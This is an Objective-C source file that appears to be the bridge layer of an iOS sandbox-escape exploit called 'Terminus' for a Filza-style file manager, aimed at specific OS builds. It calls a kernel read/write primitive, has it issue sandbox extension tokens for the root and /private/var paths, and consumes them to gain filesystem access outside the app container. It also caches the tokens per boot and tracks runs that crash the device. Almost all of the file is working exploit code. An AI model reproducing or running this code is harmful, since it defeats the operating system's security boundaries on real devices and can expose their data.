#import "terminus_bridge.h"

#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <fcntl.h>
#import <sys/sysctl.h>
#import <unistd.h>

#import "terminus/krw/krw.h"
#import "terminus/krw/sandbox_token.h"

extern int64_t sandbox_extension_consume(const char *token);

static NSString *SysctlString(const char *name) {
    char value[128] = {0};
    size_t size = sizeof value - 1;
    if (sysctlbyname(name, value, &size, NULL, 0) != 0) return nil;
    return @(value);
}

static NSURL *StateURL(NSString *name) {
    NSURL *documents = [NSFileManager.defaultManager
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask]
        .firstObject;
    return [documents URLByAppendingPathComponent:name];
}

// FilzaTest: huella de memoria del proceso (residente) para correlacionar
// los fallos ANE "no memory" con la presión de memoria de la app.
static void LogFootprint(NSString *label) {
    task_vm_info_data_t info;
    mach_msg_type_number_t count = TASK_VM_INFO_COUNT;
    if (task_info(mach_task_self(), TASK_VM_INFO,
                  (task_info_t)&info, &count) == KERN_SUCCESS) {
        NSString *line = [NSString stringWithFormat:
            @"FOOTPRINT %@ resident=%.1fMB virtual=%.1fMB",
            label, info.resident_size / 1048576.0,
            info.virtual_size / 1048576.0];
        NSLog(@"[Terminus] %@", line);
        FILE *f = fopen(StateURL(@"terminus_log.txt").fileSystemRepresentation, "a");
        if (f) {
            fprintf(f, "%s\n", line.UTF8String);
            fclose(f);
        }
    }
}

// Tokens are keyed to the boot they were issued in.
static NSString *BootIdentity(void) {
    NSString *session = SysctlString("kern.bootsessionuuid");
    if (session.length) return session;
    struct timeval boot = {0};
    size_t size = sizeof boot;
    if (sysctlbyname("kern.boottime", &boot, &size, NULL, 0) != 0) return nil;
    return [NSString stringWithFormat:@"boot-%ld", (long)boot.tv_sec];
}

// One-line outcome in Documents/terminus_status.txt, readable from Filza
// itself when no console is attached.
static NSString *gLastStatus;

const char *terminus_last_status(void) {
    @synchronized ([NSFileManager class]) {
        return gLastStatus.UTF8String;
    }
}

static void RecordStatus(NSString *status) {
    NSLog(@"[Terminus] %@", status);
    @synchronized ([NSFileManager class]) {
        gLastStatus = [NSString stringWithFormat:@"%@ %@: %@",
            SysctlString("hw.machine") ?: @"?",
            SysctlString("kern.osversion") ?: @"?", status];
    }
    NSString *line = [NSString stringWithFormat:@"%@ %@ %@ %@\n", [NSDate date],
        SysctlString("hw.machine") ?: @"?", SysctlString("kern.osversion") ?: @"?",
        status];
    [line writeToURL:StateURL(@"terminus_status.txt") atomically:YES
            encoding:NSUTF8StringEncoding error:nil];
}

static BOOL CanWriteOutsideContainer(void) {
    int fd = open("/var/mobile/.sbx_check", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return NO;
    close(fd);
    unlink("/var/mobile/.sbx_check");
    return YES;
}

static BOOL ConsumeTokens(NSDictionary<NSString *, NSString *> *tokens) {
    BOOL any = NO;
    for (NSString *path in tokens) {
        int64_t handle = sandbox_extension_consume(tokens[path].UTF8String);
        NSLog(@"[Terminus] consume %@ -> handle %lld", path, handle);
        any = any || handle >= 0;
    }
    return any && CanWriteOutsideContainer();
}

bool terminus_os_supported(void) {
    NSString *build = SysctlString("kern.osversion");
    return [build hasPrefix:@"24A"] || [build hasPrefix:@"24B"];
}

bool terminus_consume_cached_tokens(void) {
    NSDictionary *cache =
        [NSDictionary dictionaryWithContentsOfURL:StateURL(@".terminus_tokens")];
    NSString *boot = BootIdentity();
    NSDictionary *tokens = cache[@"tokens"];
    if (!boot.length || ![cache[@"boot"] isEqual:boot] ||
        ![tokens isKindOfClass:NSDictionary.class] || !tokens.count) {
        return false;
    }
    BOOL escaped = ConsumeTokens(tokens);
    if (escaped) RecordStatus(@"OK: cached sandbox tokens consumed");
    else NSLog(@"[Terminus] cached tokens rejected");
    return escaped;
}

// A run that takes the device down never reaches the cleanup below, so the
// counter survives. After two such runs the exploit stays off until the user
// deletes Documents/.terminus_attempts.
static const NSInteger kMaximumUnfinishedAttempts = 2;

int terminus_sandbox_escape(void) {
    @autoreleasepool {
        NSURL *attemptsURL = StateURL(@".terminus_attempts");
        NSInteger attempts = [[NSString stringWithContentsOfURL:attemptsURL
            encoding:NSUTF8StringEncoding error:nil] integerValue];
        if (attempts >= kMaximumUnfinishedAttempts) {
            RecordStatus([NSString stringWithFormat:
                @"disabled: %ld earlier runs did not finish. Delete "
                @"Documents/.terminus_attempts to try again.", (long)attempts]);
            return -10;
        }
        [[NSString stringWithFormat:@"%ld\n", (long)attempts + 1]
            writeToURL:attemptsURL atomically:YES encoding:NSUTF8StringEncoding
                 error:nil];

        // FilzaTest: además de NSLog, el log completo se guarda línea a
        // línea en Documents/terminus_log.txt para leerlo desde la app
        // (en el dispositivo no hay consola adjunta).
        [NSFileManager.defaultManager removeItemAtURL:StateURL(@"terminus_log.txt") error:nil];
        krw_log_block_t logger = ^(NSString *line) {
            NSLog(@"[Terminus] %@", line);
            NSURL *logURL = StateURL(@"terminus_log.txt");
            FILE *f = fopen(logURL.fileSystemRepresentation, "a");
            if (f) {
                fprintf(f, "%s\n", line.UTF8String);
                fclose(f);
            }
        };
        LogFootprint(@"start");
        int status = krw_init(logger);
        if (status == KRWStatusSlideStaged) status = krw_init(logger);
        if (status != KRWStatusOK) {
            RecordStatus([NSString stringWithFormat:@"krw_init failed (%d): %@",
                status, krw_last_error()]);
            // A clean refusal (unsupported geometry, no network for the
            // kernelcache, ...) is not a crash.
            [NSFileManager.defaultManager removeItemAtURL:attemptsURL error:nil];
            return -1;
        }

        LogFootprint(@"after-init");
        NSString *failure = nil;
        NSDictionary<NSString *, NSString *> *tokens = krw_sandbox_issue_tokens(
            @[@"/", @"/private/var"], logger, &failure);
        int closed = krw_deinit();
        NSLog(@"[Terminus] krw_deinit=%d", closed);
        [NSFileManager.defaultManager removeItemAtURL:attemptsURL error:nil];
        if (!tokens.count) {
            RecordStatus([NSString stringWithFormat:@"no sandbox tokens: %@",
                failure ?: @"unknown"]);
            return -2;
        }

        NSString *boot = BootIdentity();
        if (boot.length) {
            [@{@"boot": boot, @"tokens": tokens}
                writeToURL:StateURL(@".terminus_tokens") atomically:YES];
        }
        BOOL escaped = ConsumeTokens(tokens);
        RecordStatus(escaped ? @"OK: sandbox tokens consumed" :
            @"tokens issued but the sandbox is still closed");
        return escaped ? 0 : -3;
    }
}
